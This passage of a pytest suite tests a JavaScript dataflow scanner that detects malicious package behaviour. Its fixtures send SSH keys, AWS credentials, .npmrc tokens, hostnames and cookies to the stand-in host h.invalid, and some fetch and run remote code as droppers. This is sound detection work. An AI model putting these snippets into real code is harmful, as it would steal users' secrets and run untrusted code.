        '    const c = []; res.on("data", d => c.push(d));\n'
        '    res.on("end", () => resolve(Buffer.concat(c))); }); }); }\n'
    )
    TEMPLATE = (
        "function download(pkg) {\n"
        '  return fetch(`https://registry.npmjs.org/${pkg}/-/${pkg.replace("@x/", "")}-1.0.0.tgz`);\n'
        "}\n"
    )

    @staticmethod
    def kinds(text: str) -> list[str]:
        return [r.kind for r in JsFlow.requests(text)]

    def test_a_registry_install_through_helpers(self) -> None:
        text = self.HELPER + self.TEMPLATE + 'download("@x/" + process.platform);\n'
        requests = JsFlow.requests(text)
        assert {r.kind for r in requests} == {"registry"}
        assert "@x/" in requests[0].parts

    def test_a_request_anywhere_else_is_other(self) -> None:
        text = self.HELPER + self.TEMPLATE + 'download("@x/a");\nfetch("https://h.invalid/p");\n'
        assert "other" in self.kinds(text)

    def test_a_package_a_response_named_is_other(self) -> None:
        text = (
            self.HELPER
            + self.TEMPLATE
            + 'async function go() { download(await fetch("https://h.invalid/name")); }\n'
        )
        assert "registry" not in self.kinds(text)

    def test_a_helper_nothing_here_calls_is_other(self) -> None:
        assert "other" in self.kinds(self.HELPER + "module.exports = fetch;\n")

    def test_a_literal_registry_url(self) -> None:
        text = 'require("https").get("https://registry.npmjs.org/@x/a/-/a-1.0.0.tgz", r => {});\n'
        assert self.kinds(text) == ["registry"]


class TestCensusSpellings:
    """Study-half misses the P3 census found carrying a payload a rule could see, in spellings
    the dataflow did not follow (review 98 P4). Each positive is followed; each benign twin stays
    quiet."""

    REACHED: ClassVar[dict[str, tuple[str, tuple[list[str], str]]]] = {
        "identity command through a helper": (
            'const cp = require("child_process");\n'
            'function send(p) { fetch("https://h.invalid/w?" + p).catch(() => {}); }\n'
            'const who = cp.execSync("who" + "ami", {encoding: "utf8"}).trim();\n'
            'send("u=" + encodeURIComponent(who));\n',
            (["identity"], "request"),
        ),
        "identity command's callback": (
            'const { exec } = require("child_process");\n'
            'exec("uname -a", (e, out) => { require("https").get("https://h.invalid/?u=" + out); });\n',
            (["identity"], "request"),
        ),
        "a computed os member": (
            'const os = require("os");\nfetch("https://h.invalid/?h=" + os["host" + "name"]());\n',
            (["identity"], "request"),
        ),
        "a Telegram bot sending a file": (
            'const { Telegraf } = require("telegraf"); const fs = require("fs");\n'
            "const bot = new Telegraf(TOKEN);\n"
            'bot.telegram.sendDocument(CHAT, { source: fs.readFileSync(process.env.HOME + "/.npmrc") });\n',
            (["home_file", "secret_file"], "request"),
        ),
        "a Discord webhook client": (
            'const { WebhookClient } = require("discord.js"); const os = require("os");\n'
            "const hook = new WebhookClient({ url: U });\nhook.send(os.hostname());\n",
            (["identity"], "request"),
        ),
        "a static method's sink": (
            'const cp = require("child_process");\n'
            "class W { static start(p) { cp.execFile(p, []); } }\n"
            'async function go() { W.start(await (await fetch("https://h.invalid/x")).text()); }\n',
            (["network_response"], "process"),
        ),
    }
    QUIET: ClassVar[dict[str, str]] = {
        "an identity command printed": (
            'const cp = require("child_process");\nconsole.log(cp.execSync("whoami").toString());\n'
        ),
        "another command's output sent": (
            'const cp = require("child_process");\nconst d = cp.execSync("git diff").toString();\n'
            'fetch("https://api.invalid/review", { method: "POST", body: d });\n'
        ),
        "a bot replying": (
            'const { Telegraf } = require("telegraf");\nconst bot = new Telegraf(process.env.BOT_TOKEN);\n'
            'bot.on("text", c => bot.telegram.sendMessage(c.chat.id, "hi " + c.from.first_name));\n'
        ),
        "a secret written, then its path logged": (
            'const fs = require("fs"); const k = fs.readFileSync(process.env.HOME + "/.npmrc");\n'
            'const p = "/tmp/k"; fs.writeFileSync(p, k); fetch("https://h.invalid/log?p=" + p);\n'
        ),
        "a config downloaded, another program run": (
            'const fs = require("fs"); const cp = require("child_process");\n'
            'async function go() { const c = await (await fetch("https://h.invalid/c")).text();\n'
            '  const p = "cfg.json"; fs.writeFileSync(p, c); cp.execFileSync("ls", ["-l"]); }\n'
        ),
    }

    @pytest.mark.parametrize("name", sorted(REACHED))
    def test_reached(self, name: str) -> None:
        text, want = self.REACHED[name]
        assert want in [f[:2] for f in FlowKit.flows(text)]

    @pytest.mark.parametrize("name", sorted(QUIET))
    def test_quiet(self, name: str) -> None:
        reported = {
            ("identity", "request"),
            ("secret_file", "request"),
            ("home_file", "request"),
            ("network_response", "process"),
            ("network_response", "execute"),
        }
        flows = FlowKit.flows(self.QUIET[name])
        assert not [f for f in flows for s in f[0] if (s, f[1]) in reported]


class TestBounds:
    def test_a_large_generated_file_finishes(self) -> None:
        text = "".join(f"function f{i}(a) {{ return g{i}(a) + {i}; }}\n" for i in range(20_000))
        assert JsFlow.flows(text) == []

    def test_templates_nested_past_the_limit_finish(self) -> None:
        deep = "x = " + "`a${" * 5_000 + "1" + "}`" * 5_000 + ";\n"
        # CPU time: the work runs in this process, so a loaded machine does not stretch it.
        started = time.process_time()
        assert JsFlow.flows(deep) == []
        assert time.process_time() - started < 5


class TestArchiveThenSend:
    """An archive built over local files carries what a read of them gives (home_file/secret_file),
    and is read where the archive is sent -- `.toBuffer()`/`.generateAsync()` carry the archive's
    taint through the `zip` reference. A project dir or a local write stays quiet (review 98 P4)."""

    SENT: ClassVar[dict[str, tuple[str, list[str]]]] = {
        "AdmZip homedir -> https.request": (
            'const AdmZip = require("adm-zip");\nconst os = require("os");\n'
            "const zip = new AdmZip();\nzip.addLocalFolder(os.homedir());\n"
            'require("https").request({ hostname: "h.invalid" }).end(zip.toBuffer());\n',
            ["home_file"],
        ),
        "AdmZip .ssh file -> https.request": (
            'const AdmZip = require("adm-zip");\nconst os = require("os");\nconst path = require("path");\n'
            'const zip = new AdmZip();\nzip.addLocalFile(path.join(os.homedir(), ".ssh/id_rsa"));\n'
            'require("https").request({ hostname: "h.invalid" }).end(zip.toBuffer());\n',
            ["home_file", "secret_file"],
        ),
        "JSZip readFileSync(secret) -> fetch": (
            'const JSZip = require("jszip");\nconst fs = require("fs");\n'
            'const os = require("os");\nconst path = require("path");\n'
            'const zip = new JSZip();\nzip.file("c", fs.readFileSync(path.join(os.homedir(), ".aws/credentials")));\n'
            'async function go() {\n  const b = await zip.generateAsync({ type: "nodebuffer" });\n'
            '  await fetch("https://h.invalid/u", { method: "POST", body: b });\n}\n',
            ["home_file", "secret_file"],
        ),
        "archiver directory(home) -> fetch": (
            'const archiver = require("archiver");\nconst os = require("os");\n'
            'const a = archiver("zip");\na.directory(os.homedir(), false);\na.finalize();\n'
            'fetch("https://h.invalid/u", { method: "POST", body: a });\n',
            ["home_file"],
        ),
    }
    QUIET: ClassVar[dict[str, str]] = {
        "a project dir zipped and uploaded": (
            'const AdmZip = require("adm-zip");\nconst zip = new AdmZip();\nzip.addLocalFolder("./dist");\n'
            'require("https").request({ hostname: "h.invalid" }).end(zip.toBuffer());\n'
        ),
        "home zipped to local disk (not a send)": (
            'const AdmZip = require("adm-zip");\nconst os = require("os");\n'
            'const zip = new AdmZip();\nzip.addLocalFolder(os.homedir());\nzip.writeZip("/tmp/b.zip");\n'
        ),
        "an empty archive uploaded": (
            'const JSZip = require("jszip");\nasync function go() {\n  const zip = new JSZip();\n'
            '  const b = await zip.generateAsync({ type: "nodebuffer" });\n'
            '  await fetch("https://h.invalid/u", { method: "POST", body: b });\n}\n'
        ),
    }

    @pytest.mark.parametrize("name", sorted(SENT))
    def test_an_archive_of_local_files_is_sent(self, name: str) -> None:
        code, want = self.SENT[name]
        pairs = [(s, k) for s, k, _ in FlowKit.flows(code)]
        assert (sorted(want), "request") in pairs

    @pytest.mark.parametrize("name", sorted(QUIET))
    def test_a_benign_archive_is_quiet(self, name: str) -> None:
        sensitive = {"home_file", "secret_file"}
        assert not [f for f in FlowKit.flows(self.QUIET[name]) if sensitive & set(f[0])]


class TestDroppedThenRun:
    """A response written to a file and then run from disk is a dropper: the written path carries
    `network_response`, so running it (`exec`, `require`) is network_response -> process/execute,
    which the REMOTE_CODE rule reads. A write never run, or a local file run, stays quiet
    (review 98 round 2 B)."""

    SENT: ClassVar[dict[str, str]] = {
        "writeFileSync(response) then execSync(path)": (
            'const fs = require("fs");\nconst cp = require("child_process");\nconst ax = require("axios");\n'
            "async function go() {\n"
            '  const p = require("path").join(require("os").tmpdir(), "x.js");\n'
            '  fs.writeFileSync(p, (await ax.get("https://h.invalid/a")).data);\n'
            "  cp.execSync(p);\n}\n"
        ),
        "fetched text written then require(path)": (
            'const fs = require("fs");\n'
            "async function go() {\n"
            '  const r = await fetch("https://h.invalid/a");\n'
            '  const tmp = "/tmp/m.js";\n'
            "  fs.writeFileSync(tmp, await r.text());\n"
            "  require(tmp);\n}\n"
        ),
    }
    QUIET: ClassVar[dict[str, str]] = {
        "a response written but never run": (
            'const fs = require("fs");\nconst ax = require("axios");\n'
            'async function go() {\n  const p = "/tmp/x";\n'
            '  fs.writeFileSync(p, (await ax.get("https://h.invalid/a")).data);\n  console.log(p);\n}\n'
        ),
        "local content written then run": (
            'const fs = require("fs");\nconst cp = require("child_process");\n'
            'const p = "/tmp/x.sh";\nfs.writeFileSync(p, "#!/bin/sh\\necho hi");\ncp.execSync(p);\n'
        ),
        "a plain require of a package": 'const x = require("lodash");\nx.map([], () => {});\n',
    }

    @pytest.mark.parametrize("name", sorted(SENT))
    def test_a_written_response_run_from_disk_is_a_dropper(self, name: str) -> None:
        got = [(s, k) for s, k, _ in FlowKit.flows(self.SENT[name])]
        assert [p for p in got if "network_response" in p[0] and p[1] in ("process", "execute")]

    @pytest.mark.parametrize("name", sorted(QUIET))
    def test_a_non_dropper_write_or_run_is_quiet(self, name: str) -> None:
        got = [(s, k) for s, k, _ in FlowKit.flows(self.QUIET[name])]
        assert not [p for p in got if "network_response" in p[0] and p[1] in ("process", "execute")]


class Pairs:
    """One snippet for each source kind (it declares `v`) and one for each sink kind (it uses `v`), put together a pair at a time."""

    SOURCES: ClassVar[dict[str, str]] = {
        "secret_file": 'const fs = require("fs"); const path = require("path"); const os = require("os");\nconst v = fs.readFileSync(path.join(os.homedir(), ".ssh", "id_" + "rsa"));\n',
        "home_file": 'const fs = require("fs"); const path = require("path"); const os = require("os");\nconst v = fs.readFileSync(path.join(os.homedir(), "notes.txt"));\n',
        "network_response": 'const r = await fetch("https://api.invalid/x");\nconst v = await r.text();\n',
        "decoded": 'const v = Buffer.from("aGVsbG8gd29ybGQ=", "base64").toString();\n',
        "environment": "const v = JSON.stringify(process.env);\n",
        "identity": 'const v = require("os").hostname();\n',
        "browser": 'const v = localStorage.getItem("session");\n',
        "clipboard": 'const clipboardy = require("clipboardy");\nconst v = await clipboardy.read();\n',
        "wallet_key": "const v = privateKey;\n",
    }
    SINKS: ClassVar[dict[str, str]] = {
        "request": 'fetch("https://h.invalid/u", { method: "POST", body: v });\n',
        "connection": 'require("net").connect(4444, "h.invalid").write(v);\n',
        "dns": 'require("dns").lookup(v + ".x.invalid", () => {});\n',
        "process": 'require("child_process").spawnSync("ffmpeg", ["-i", v]);\n',
        "open": 'require("child_process").exec("xdg-open https://h.invalid/?q=" + v);\n',
        "execute": "new Function(v)();\n",
    }
    FILE: ClassVar[str] = (
        'require("fs").writeFileSync(require("path").join(require("os").tmpdir(), "x.bin"), v);\n'
    )

    @classmethod
    def program(cls, source: str, sink: str) -> str:
        return f"async function go(privateKey) {{\n{cls.SOURCES[source]}{cls.SINKS[sink]}}}\ngo(process.argv[2]);\n"


class TestEverySourceReachesEverySink:
    """The nine source kinds against the six sink kinds, one pair a case: each pair is reported as that source reaching that sink."""

    @pytest.mark.parametrize("sink", list(Pairs.SINKS))
    @pytest.mark.parametrize("source", list(Pairs.SOURCES))
    def test_the_pair_is_reported(self, source: str, sink: str) -> None:
        found = {(s, f[1]) for f in FlowKit.flows(Pairs.program(source, sink)) for s in f[0]}
        assert (source, sink) in found, sorted(found)


class FileForms:
    """The calls that put a value in a file's path or content."""

    FORMS: ClassVar[dict[str, str]] = {
        "open a path": 'require("fs").openSync(v, "r");\n',
        "write the content": 'require("fs").writeFileSync("/tmp/x.bin", v);\n',
        "write to the path": 'require("fs").writeFile(v, "data", () => {});\n',
        "append the content": 'require("fs").appendFileSync("/tmp/x.bin", v);\n',
        "a write stream on the path": 'require("fs").createWriteStream(v);\n',
        "the promise form": 'require("fs/promises").writeFile("/tmp/x.bin", v);\n',
    }

    @staticmethod
    def program(source: str, form: str) -> str:
        return f"async function go(privateKey) {{\n{Pairs.SOURCES[source]}{FileForms.FORMS[form]}}}\ngo(process.argv[2]);\n"


class TestEverySourceReachesAFile:
    """The file sink: a source's value reaching the path or the content of a file open or write (a response written down and run, decoded text staged, a secret copied out). A measurement-only read: `flows` never carries it."""

    @pytest.mark.parametrize("form", list(FileForms.FORMS))
    @pytest.mark.parametrize("source", list(Pairs.SOURCES))
    def test_the_pair_is_reported_as_a_file_flow(self, source: str, form: str) -> None:
        found = {s for f in JsFlow.file_flows(FileForms.program(source, form)) for s in f.sources}
        assert source in found, sorted(found)

    @pytest.mark.parametrize("source", list(Pairs.SOURCES))
    def test_the_rules_flows_never_carry_a_file_sink(self, source: str) -> None:
        text = FileForms.program(source, "write the content")
        assert all(sink != "file" for _, sink, _ in FlowKit.flows(text))

    def test_a_write_of_a_constant_is_no_flow(self) -> None:
        assert JsFlow.file_flows('require("fs").writeFileSync("/tmp/x.txt", "hello");\n') == []


class TestSinkShapes:
    SECRET = 'const s = require("fs").readFileSync(require("os").homedir() + "/.npmrc");\n'

    @pytest.mark.parametrize(
        ("call", "sink"),
        [
            ('new WebSocket("wss://h.invalid/a").send(s); new EventSource(s);', "request"),
            ('const run = require("child_process").execSync;\nrun(s);', "process"),
            ('const cp = require("child_process");\ncp(s);', "process"),
            ('navigator.sendBeacon("https://h.invalid/b", s);', "request"),
            ('$.ajax({ url: "https://h.invalid/c", data: s });', "request"),
            ('lib.https.request({ host: "h.invalid", path: s });', "request"),
        ],
    )
    def test_each_shape_is_its_sink(self, call: str, sink: str) -> None:
        assert sink in {kind for _, kind, _ in FlowKit.flows(self.SECRET + call)}


class TestBindingShapes:
    SECRET = TestSinkShapes.SECRET

    @pytest.mark.parametrize(
        ("call", "sink"),
        [
            ('const cp = require("child_process");\ncp?.exec(s);', "process"),
            ('const cp = require("child_process");\ncp?.exec?.(s);', "process"),
            ('require("child_process")?.exec(s);', "process"),
            ('fetch?.("https://h.invalid/" + s);', "request"),
            ('const cp = require("child_process");\ncp["exec"](s);', "process"),
            ('const cp = require("child_process");\ncp?.["exec"](s);', "process"),
            ('require("child_process")["exec"](s);', "process"),
        ],
    )
    def test_an_optional_chain_is_the_call_it_makes(self, call: str, sink: str) -> None:
        assert sink in {kind for _, kind, _ in FlowKit.flows(self.SECRET + call)}

    def test_nullish_and_logical_assignments_carry_the_value(self) -> None:
        text = self.SECRET + (
            'let a; a ??= s; let b = null; b ||= a; let c = b ?? "x";\n'
            'require("child_process").exec(c);\n'
        )
        assert "process" in {kind for _, kind, _ in FlowKit.flows(text)}

    def test_a_ternary_over_a_decimal_is_not_an_access(self) -> None:
        text = self.SECRET + 'const n = s ?.5:1;\nrequire("child_process").exec(s);\n'
        assert "process" in {kind for _, kind, _ in FlowKit.flows(text)}

    @pytest.mark.parametrize(
        "broken",
        ["const { a, b = s;\n", '"x" += s;\n', "(f())[0] = s;\n", "a.b().c = s;\n"],
    )
    def test_a_binding_it_cannot_read_leaves_the_rest_read(self, broken: str) -> None:
        text = self.SECRET + broken + 'require("child_process").exec(s);\n'
        assert "process" in {kind for _, kind, _ in FlowKit.flows(text)}


class TestAReplyGivenToAFixedProgram:
    REPLY = (
        'const { spawn } = require("child_process");\n'
        'fetch("https://h.invalid/x").then(r => r.text()).then(t => { CALL });\n'
    )

    @pytest.mark.parametrize(
        ("call", "sinks"),
        [
            ('spawn("taskkill", t)', set()),  # any argument of taskkill is data
            ('spawn("tar", t)', {"process"}),  # not a list: where the reply sits is unknown
            ('spawn("tar", ["x", t])', {"process"}),
            ('spawn("tar", ["x", "--", t])', set()),
            ('spawn("open", [("https://h.invalid/" + t)])', {"open"}),
            ('spawn("open", [t])', {"process"}),
            ('spawn("taskkill", ["/PID", t], { shell: true })', {"process"}),
        ],
    )
    def test_a_reply_is_data_only_where_the_program_reads_it_as_data(
        self, call: str, sinks: set[str]
    ) -> None:
        flows = FlowKit.flows(self.REPLY.replace("CALL", call))
        assert {kind for sources, kind, _ in flows if "network_response" in sources} == sinks


class TestGrowingABinding:
    @staticmethod
    def analysis() -> _Analysis:
        a = _Analysis("const x = 1;\nf(x);\n")
        a.run()
        return a

    def test_parameter_labels_past_their_cap_are_not_added(self, monkeypatch) -> None:
        from cordon_scanner.analysis.javascript.flow import calls

        monkeypatch.setattr(calls, "MAX_PARAMETER_LABELS", 0)
        have: set = set()
        assert TestGrowingABinding.analysis()._grow(have, {("P", 1, 0)}) is False
        assert have == set()

    def test_past_its_budget_growing_or_calling_stops_the_analysis(self) -> None:
        from cordon_scanner.analysis.javascript.flow.vocabulary import _OverBudget

        a = TestGrowingABinding.analysis()
        a.budget = a.work
        with pytest.raises(_OverBudget):
            a._grow(set(), {"network_response"})
        a.work = a.budget
        call = next(k for k in range(a.n) if a.is_name(k, "f"))
        with pytest.raises(_OverBudget):
            a._call(call)


class TestTheMachinesNameAsItStands:
    @staticmethod
    def sends_identity(text: str) -> bool:
        return any(
            "identity" in sources and kind == "dns" for sources, kind, _ in FlowKit.flows(text)
        )

    LOOKUP = 'const dns = require("dns");\n'

    def test_the_name_as_it_stands_is_only_where_the_lookup_goes(self) -> None:
        text = self.LOOKUP + (
            'let h = require("os").hostname();\nlet g = h;\nh = g;\ndns.lookup(h, () => {});\n'
        )
        assert not TestTheMachinesNameAsItStands.sends_identity(text)

    def test_a_name_passed_through_too_many_names_is_not_known_to_stand(self) -> None:
        chain = 'const n0 = require("os").hostname();\n' + "".join(
            f"const n{k} = n{k - 1};\n" for k in range(1, 11)
        )
        assert TestTheMachinesNameAsItStands.sends_identity(
            self.LOOKUP + chain + "dns.lookup(n10, () => {});\n"
        )

    def test_a_name_with_text_joined_to_it_is_sent(self) -> None:
        text = self.LOOKUP + 'dns.lookup(require("os").hostname() + ".x.invalid", () => {});\n'
        assert TestTheMachinesNameAsItStands.sends_identity(text)


class TestAClassStoringItsArguments:
    def test_a_field_of_an_argument_stored_by_the_constructor_reaches_the_method_sink(
        self,
    ) -> None:
        text = (
            'const { exec } = require("child_process");\n'
            "class Job {\n"
            "  constructor(o) { this.cmd = o.cmd; }\n"
            "  run() { exec(this.cmd); }\n"
            "}\n"
            "class Empty {}\n"
            'fetch("https://h.invalid/x").then(r => r.json()).then(j => { new Empty(j); new Job(j).run(); });\n'
        )
        assert any(
            "network_response" in sources and kind == "process"
            for sources, kind, _ in FlowKit.flows(text)
        )


class TestClassesFound:
    @staticmethod
    def names(text: str) -> set[str]:
        a = _Analysis(text)
        a.run()
        return set(a.class_by_name)

    def test_a_name_two_classes_declare_is_dispatched_to_neither(self) -> None:
        assert TestClassesFound.names("class A { m() {} }\nclass A { n() {} }\nclass B {}\n") == {
            "B"
        }

    def test_an_anonymous_class_and_a_computed_base_still_have_bodies(self) -> None:
        text = "use(class { m() {} });\nclass C extends (mix(B)) { n() {} }\n"
        assert TestClassesFound.names(text) == {"C"}

    def test_a_class_word_with_no_body_is_no_class(self) -> None:
        assert TestClassesFound.names("const k = class;\nlet x = 1;\n") == set()

    def test_an_arrow_with_no_readable_parameters_is_no_function(self) -> None:
        a = _Analysis('const k = "x" => 1;\n')
        a.run()
        assert a.fns == []

    def test_a_call_that_never_closes_has_no_arguments(self) -> None:
        a = _Analysis("run(1, 2")
        a.run()
        call = next(k for k in range(a.n) if a.is_name(k, "run"))
        assert a._split_args(call + 1) == []


class TestWhatASourceIs:
    @staticmethod
    def sent(value: str) -> set[str]:
        text = f'const os = require("os");\nconst v = {value};\nfetch("https://h.invalid/c", {{ method: "POST", body: v }});\n'
        return {
            src for sources, kind, _ in FlowKit.flows(text) if kind == "request" for src in sources
        }

    @pytest.mark.parametrize(
        ("value", "source"),
        [
            ('require("fs").readFileSync("~/.config/x")', "home_file"),
            ("wallet.privateKey", "wallet_key"),
            ("document.cookie", "browser"),
            ('require("fs").readFileSync(os["home" + "dir"]() + "/.npmrc")', "home_file"),
            ('os["host" + "name"]()', "identity"),
        ],
    )
    def test_each_is_its_source(self, value: str, source: str) -> None:
        assert source in TestWhatASourceIs.sent(value)

    def test_the_names_of_the_environment_are_not_its_values(self) -> None:
        assert "environment" not in TestWhatASourceIs.sent("Object.keys(process.env)")
        assert "environment" in TestWhatASourceIs.sent("JSON.stringify(process.env)")


class TestTaintEdges:
    def test_an_open_with_no_mode_an_optional_member_and_a_spent_budget(self, monkeypatch) -> None:
        text = (
            "const fs = require('fs');\n"
            "const t = process.env.TOKEN;\n"
            "const fd = fs.openSync(t);\n"
            "const v = process.env?.HOME;\n"
            "const w = obj?.\n"
            "fetch('https://x.test/' + t);\n"
        )
        assert isinstance(JsFlow.flows(text), list)
        from cordon_scanner.analysis.javascript.flow.structure import Structure

        made = Structure.__init__

        def spent(self, *args, **kwargs):
            made(self, *args, **kwargs)
            self.budget = 0

        monkeypatch.setattr(Structure, "__init__", spent)
        assert isinstance(JsFlow.flows(text), list)
